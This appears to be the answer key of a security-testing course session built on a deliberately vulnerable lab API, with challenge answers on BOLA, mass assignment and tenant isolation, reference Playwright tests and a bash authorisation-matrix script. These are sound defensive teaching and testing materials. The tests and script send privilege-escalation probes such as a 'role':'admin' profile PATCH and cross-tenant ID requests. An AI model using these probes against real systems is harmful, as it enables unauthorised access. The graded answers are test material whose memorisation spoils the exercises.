**Explanation:** C – correct: a `404` identical to the one for a non-existent ID reveals neither that the report exists nor who owns it, so ID enumeration yields nothing. QA compares status, body and response time for the foreign ID against a non-existent ID. A – wrong: a `200` (even empty) shows the resource exists and can hide a partial BOLA. B – wrong: FinPulse reserves `403` for "same tenant, insufficient role" (e.g. a `viewer` on a `confidential` report), and this message also leaks the owning tenant. D – wrong: the user is already authenticated, so a login redirect is the wrong answer to an authorisation problem.

#### Challenge 9.10 – What Does the Viewer Get on the Confidential Report? (`sec-s4-8`)

**Accepted answers:** `403`, `403 Forbidden`, `HTTP 403`, `403 forbidden insufficient permissions`

**Explanation:** 403 – same tenant, insufficient role: `403 {"error":"forbidden","message":"Insufficient permissions"}`. The FinPulse policy from 3.3: other tenant → `404` (don't confirm existence), same tenant but wrong role/owner → `403`. `404` would be wrong here: Vera belongs to Org Alpha and the object exists for her organisation. `200` is the vulnerable-mode bug (FP-SEC-406, the `confidential` classification is not enforced). `401` means not authenticated, and Vera is authenticated.

#### Challenge 9.11 – The Profile Mass-Assignment Test, in Order (`sec-s4-7`)

**Correct answer:**

1. `GET /api/v1/profile`: record the current `role`, `tenantId`, `isVerified`, `creditLimit` values
2. `PATCH /api/v1/profile` with the legitimate field plus sensitive fields: `{"displayName":"Alice QA","role":"admin","creditLimit":999999}`
3. Send `GET /api/v1/profile` again and compare every field with its initial value
4. Check the real effect: with the same account (after re-login) call `GET /api/v1/admin/users`
5. Conclusion: in SECURE the whole request is rejected with `400` "Field not allowed: role" and the profile stays unchanged; any changed sensitive field = bug, reported with all 4 responses

**Explanation:** Without the baseline (step 1) you can't prove the value changed because of your request. The `PATCH` response alone is not enough: some APIs return `200` and ignore the fields, others save them without echoing them. That is why you re-read the profile (step 3). Step 4 turns "a field changed" into impact ("I became admin"), the difference between Medium and Critical. Fix: server-side DTO/allowlist, in FinPulse SECURE only `displayName` and `phone` (API3:2023).

#### Challenge 9.12 – How Many Rows Cover All Pairs? (`sec-s4-9`)

**Accepted answers:** `25`, `25 rows`, `25 cases`, `5x5`, `5 x 5`, `5×5`

**Explanation:** 25 – the identity × object pair alone needs 5 × 5 = 25 rows, and choosing the method as `(identity index + object index) mod 4` makes every row and every column contain all four methods. So 25 cases cover all identity–object, identity–method and object–method pairs. 100 is exhaustive, and 31 = 25 + 6 "risk must-haves" is the QualiAdept recommendation (pairwise does not guarantee the EXACT combination where the bug lives). 20 (5 × 4) does not cover all identity–object pairs.

#### Challenge 9.13 – Which Cells Are Never Removed from the Matrix? (`sec-s4-12`)

**Correct answer:** A + C + E

**Explanation:** A – correct: must-have 1 (BOLA with a real id). C – correct: must-have 2 (BFLA). E – correct: must-have 6 (the admin has the role, not the tenant). The full list also includes: 3 – write routes × forbidden fields (`role`, `tenantId`, `ownerId`, `isVerified`, `creditLimit`), 4 – anonymous on EVERY PROTECTED route (`401`), 5 – every sub-resource (`/comments`, `/export`) × another tenant. B – wrong: positive cases on own objects are a useful baseline, but pairwise already covers them and they are not where the risk is. D – wrong: the must-have is anonymous on PROTECTED routes, and public routes don't test authentication.

#### Challenge 9.14 – Org Alpha's Admin Deletes an Org Beta User (`sec-s4-10`)

**Accepted answers:** `404`, `404 Not Found`, `HTTP 404`

**Explanation:** 404 – "the admin has the role, not the tenant" (risk must-have no. 6 in 6.3). The role allows the function, but the object belongs to another tenant, so the cross-tenant policy applies to the admin too: `404`, without confirming that user 2001 exists. On the same row Vera, Alice and Bob get `403` (no admin role) and anonymous gets `401`. `200` is the vulnerable-mode bug (`200*` across the row). `403` would reveal that the object exists.

#### Challenge 9.15 – The List That Applies Different Rules from the Detail (`sec-s4-14`)

**Correct answer:** Line 5: `const items = reports.filter((r) => r.tenantId === req.user.tenantId);`

**Explanation:** Line 5: the list filters only by tenant and omits the classification rule from line 3, so the viewer sees confidential reports in the list (FP-SEC-408, `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N`, 5.3 Medium). The fix from the Appendix: `filter(r => r.tenantId === req.user.tenantId && (r.classification !== 'confidential' || hasRole(req.user, 'analyst')))`. Line 6 stays correct as long as `total` is computed AFTER filtering (otherwise the count still reveals hidden reports). Lines 2–3 are the detail's correct policy (`404` other tenant, `403` role). The rule: list, detail, sub-resources and export must apply the SAME policy (row AC-08 of the matrix). In lab v3 the fix is applied in secure mode, while vulnerable mode keeps the defect.

### Reflection exercises – hints

- **Chapter 2 (the sweep):** 1,000,000 × 50 ms = 50,000 s ≈ **14 hours** with a single connection; with 20 parallel connections, under an hour. The detective control: an alert on the number of `404` (or `403`) responses per account and per minute on routes with an id, plus an alert on access to objects of tenants other than the account's (possible only if the log contains the `userId`, the account's `tenantId`, the route, the object id and the status, without sensitive data). Per-account rate limiting slows the attack down, but does not fix it.
- **Chapter 5 (the denylist):** (1) a new privileged field added to the model six months later (`discountPercent`, `isPartner`) is not on the list; (2) a name variant the ORM maps to the same field (`tenant_id` vs `tenantId`, `Role`); (3) a nested object (`{"settings":{"role":"admin"}}`) or another body format (`role=admin` form-urlencoded) that bypasses the cleaning code. The test that catches the "new field" regression: a `PATCH` with an unknown field (`{"isAdmin":true}`) that must return `400`, i.e. an **allowlist that rejects unknown fields**; a denylist cannot pass that test.
- **Bonus:** First American → AC-02 (even anonymously: there was no authentication), the easiest to automate; GitHub → AC-14/AC-15 on the SSH key form, with your own account, but you needed the field's name (to be found in the form or in the model); McHire → AC-02 with an account from a test restaurant, on a neighbouring id; the default credential belongs to the inventory from Session 3.

### Practical mission – reference results of the matrix

The expected results are those in the "FinPulse vuln" and "FinPulse secure" columns of table 8.2. The points the student must explain: AC-01 and AC-16 pass in vulnerable mode because the list is filtered by tenant and authentication works; AC-03 fails in vulnerable mode even on size alone (`244 B` vs `52 B`); AC-12 fails in vulnerable mode on the export too (the CSV contains `bob@beta.finpulse.test`); AC-08 failed in secure mode in lab v2 and passes in lab v3 (FP-SEC-408 fixed; it still fails in vulnerable mode).

### Practical mission – the FP-SEC-408 fix applied in lab v3

In `lab/src/routes/reports.js`, the list and the detail use the same function, so they can no longer diverge:

```javascript
// Same classification rule for the LIST and the DETAIL view (FP-SEC-408).
const canSeeClassification = (user, r) => r.classification !== 'confidential' || hasRole(user, 'analyst');
// GET /api/v1/reports
let items = state.reports.filter((r) => r.tenantId === req.user.tenantId);
if (SECURE) items = items.filter((r) => canSeeClassification(req.user, r));
res.json({ items, total: items.length });   // total computed AFTER filtering
```

`total` is computed after filtering, so it does not reveal the number of hidden reports (Vera gets `total: 2`). `getReport` (the detail, and through it the comments) calls the same function and answers `403`. The `if (SECURE)` condition exists only because the lab deliberately keeps the defect in vulnerable mode; in a real application the filter applies unconditionally. A mission answer that proposes a shared `canRead(user, report)` function is equivalent and gets full marks.

### Practical mission – the reference solution for the Playwright tests

The complete file `security-tests/tests/s4/mission-tenant-hardening.spec.ts`:

```typescript
import { test, expect, knownVulnerability, USERS, IDS } from '../../lib/fixtures';

// S4 – reference solution of the practical mission "Tenant hardening" (handout chapter 9 + appendix).
// Each test describes the SECURE behaviour. knownVulnerability() = expected failure in the vulnerable project only;
// test.fail(true, …) = an OPEN finding that also exists in secure mode (remove the line when the fix ships).
test.describe('S4 · mission – tenant hardening beyond the obvious routes', () => {
  test.beforeEach(async ({ lab }) => lab.reset());

  test('comments inherit the report access rules (read + write, other tenant → 404)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-401 BOLA on /reports/:id/comments');
    const h = await lab.as(USERS.alice);
    expect((await request.get(`/api/v1/reports/${IDS.reportBeta}/comments`, { headers: h })).status()).toBe(404);
    const w = await request.post(`/api/v1/reports/${IDS.reportBeta}/comments`, { headers: h, data: { body: 'QA probe' } });
    expect(w.status()).toBe(404);
  });

  test('mass assignment is also blocked for form-encoded bodies', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-403 mass assignment via application/x-www-form-urlencoded');
    const h = await lab.as(USERS.alice);
    const r = await request.patch('/api/v1/profile', { headers: h, form: { role: 'admin' } });
    expect(r.status()).toBe(400);
    expect((await (await request.get('/api/v1/profile', { headers: h })).json()).role).toBe('analyst');
  });

  test('unknown fields are rejected, not silently stored (isAdmin)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-403 unknown fields merged into the user record');
    const r = await request.patch('/api/v1/profile', { headers: await lab.as(USERS.alice), data: { isAdmin: true } });
    expect(r.status()).toBe(400);
    expect(await r.json()).toEqual({ error: 'bad_request', message: 'Field not allowed: isAdmin' });
  });

  test('upper-case UUID of another tenant is still 404', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'FP-SEC-404 BOLA /invoices/:uuid (case variant)');
    const r = await request.get(`/api/v1/invoices/${IDS.invoiceBeta.toUpperCase()}`, { headers: await lab.as(USERS.alice) });
    expect(r.status()).toBe(404);
  });

  test('malformed report ids get a clean 400 (no stack trace)', async ({ lab, request, labMode }) => {
    knownVulnerability(labMode, 'A05 stack trace on malformed id (S2) – seen from S4');
    const r = await request.get(`/api/v1/reports/${IDS.reportBeta}abc`, { headers: await lab.as(USERS.bob) });
    expect(r.status()).toBe(400);
    expect(await r.text()).not.toContain('stack');
  });

  test('a viewer does not see confidential reports in the LIST either (list = detail policy)', async ({ lab, request, labMode }) => {
    // FP-SEC-408 – found in S4, fixed in secure mode (lab v3), retest = this test; still present in vulnerable mode.
    knownVulnerability(labMode, 'FP-SEC-408 GET /reports lists confidential titles/amounts to a viewer');
    const r = await request.get('/api/v1/reports', { headers: await lab.as(USERS.vera) });
    expect(r.status()).toBe(200);
    const { items, total } = await r.json();
    expect(items.map((x: { classification: string }) => x.classification)).not.toContain('confidential');
    expect(items.map((x: { id: number }) => x.id)).not.toContain(IDS.reportAlphaConfidential);
    expect(total).toBe(items.length);
  });

  test('FP-SEC-408 retest: the fix does not over-filter (analyst/admin still list the confidential report)', async ({ lab, request }) => {
    for (const user of [USERS.alice, USERS.admin]) {
      const r = await request.get('/api/v1/reports', { headers: await lab.as(user) });
      expect(r.status()).toBe(200);
      const { items } = await r.json();
      expect(items.map((x: { id: number }) => x.id), user.email).toContain(IDS.reportAlphaConfidential);
    }
  });
});
```

### Practical mission – `authz_matrix.sh`

The complete English variant from the English source ZIP, `examples/s4/tools/authz_matrix_en.sh` (the basis for the mission bonus; the course repository has the Romanian original `authz_matrix.sh`, with the same logic and cells):

```bash
#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Session 4 · The authorisation matrix (A01 · API1/API3/API5 · WSTG-ATHZ-02/04)
# English variant of authz_matrix.sh (same logic, same cells; only the printed labels are translated).
# 10 operations × 5 identities (anonymous, viewer, analyst, admin Org Alpha, analyst Org Beta). Requires bash ≥ 4 (associative arrays).
# Compares every status code with the documented SECURE POLICY and exits with 1 on any deviation (good for CI).
# ⚖️ Run ONLY against the local FinPulse lab. Default BASE: http://localhost:3000 (vulnerable); :3001 = secure.
set -u
BASE="${BASE:-http://localhost:3000}"
login() { curl -s -X POST "$BASE/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | sed -n 's/.*"token":"\([^"]*\)".*/\1/p'; }
reset() { curl -s -X POST "$BASE/__lab/reset" > /dev/null; }

reset
declare -A TOKEN=(
  [anon]=''
  [vera]="$(login vera@alpha.finpulse.test 'Viewer#2026')"
  [alice]="$(login alice@alpha.finpulse.test 'Alpha#2026')"
  [admin]="$(login admin@alpha.finpulse.test 'Admin#2026')"
  [bob]="$(login bob@beta.finpulse.test 'Beta#2026')"
)
ACTORS=(anon vera alice admin bob)
MODE=$(curl -s "$BASE/__lab/info" | sed -n 's/.*"mode":"\([a-z]*\)".*/\1/p')

# id | method | path | label (printed) | body | destructive (reset before every cell) | expected: anon vera alice admin bob
CASES=(
  "AZ-01|GET|/api/v1/reports/1043401|/reports/1043401 (A)||no|401 200 200 200 404"
  "AZ-02|GET|/api/v1/reports/1043405|/reports/1043405 (A, conf)||no|401 403 200 200 404"
  "AZ-03|GET|/api/v1/reports/1043402|/reports/1043402 (B)||no|401 404 404 404 200"
  "AZ-04|GET|/api/v1/invoices/b7e1d9a4-6c3f-4f2b-8e5a-0a9c3d7e2f11|/invoices/b7e1d9a4... (B)||no|401 404 404 404 200"
  "AZ-05|GET|/api/v1/orders/5001|/orders/5001 (A, alice)||no|401 403 200 200 404"
  "AZ-06|GET|/api/v1/admin/users|/admin/users||no|401 403 403 200 403"
  "AZ-07|POST|/api/v1/admin/export|/admin/export||no|401 403 403 200 403"
  "AZ-08|DELETE|/api/v1/admin/users/1003|/admin/users/1003 (A)||yes|401 403 403 200 403"
  "AZ-09|DELETE|/api/v1/admin/users/2001|/admin/users/2001 (B)||yes|401 403 403 404 403"
  "AZ-10|PATCH|/api/v1/profile|/profile {\"role\":\"admin\"}|{\"role\":\"admin\"}|yes|401 400 400 400 400"
)

printf 'FinPulse · authorisation matrix · %s · mode %s\n' "$BASE" "${MODE:-?}"
printf '%-6s %-7s %-27s' 'ID' 'METHOD' 'RESOURCE (/api/v1)'
for a in "${ACTORS[@]}"; do printf '%-6s' "$a"; done
printf '\n'
dev=0; cells=0
for c in "${CASES[@]}"; do
  IFS='|' read -r id method path label body destructive expected <<< "$c"
  read -r -a exp <<< "$expected"
  printf '%-6s %-7s %-27s' "$id" "$method" "$label"
  for i in "${!ACTORS[@]}"; do
    a=${ACTORS[$i]}
    [ "$destructive" = yes ] && reset
    args=(-s -o /dev/null -w '%{http_code}' -X "$method" "$BASE$path")
    [ -n "${TOKEN[$a]}" ] && args+=(-H "Authorization: Bearer ${TOKEN[$a]}")
    [ -n "$body" ] && args+=(-H 'Content-Type: application/json' -d "$body")
    got=$(curl "${args[@]}")
    cells=$((cells + 1))
    if [ "$got" = "${exp[$i]}" ]; then printf '%-6s' "$got"; else printf '%-6s' "$got*"; dev=$((dev + 1)); fi
  done
  printf '\n'
done
reset
printf '\n* = deviation from the secure policy (401 anonymous · 403 role · 404 tenant · 400 field)\n'
printf 'deviations: %d of %d cells\n' "$dev" "$cells"
[ "$dev" -eq 0 ]
```
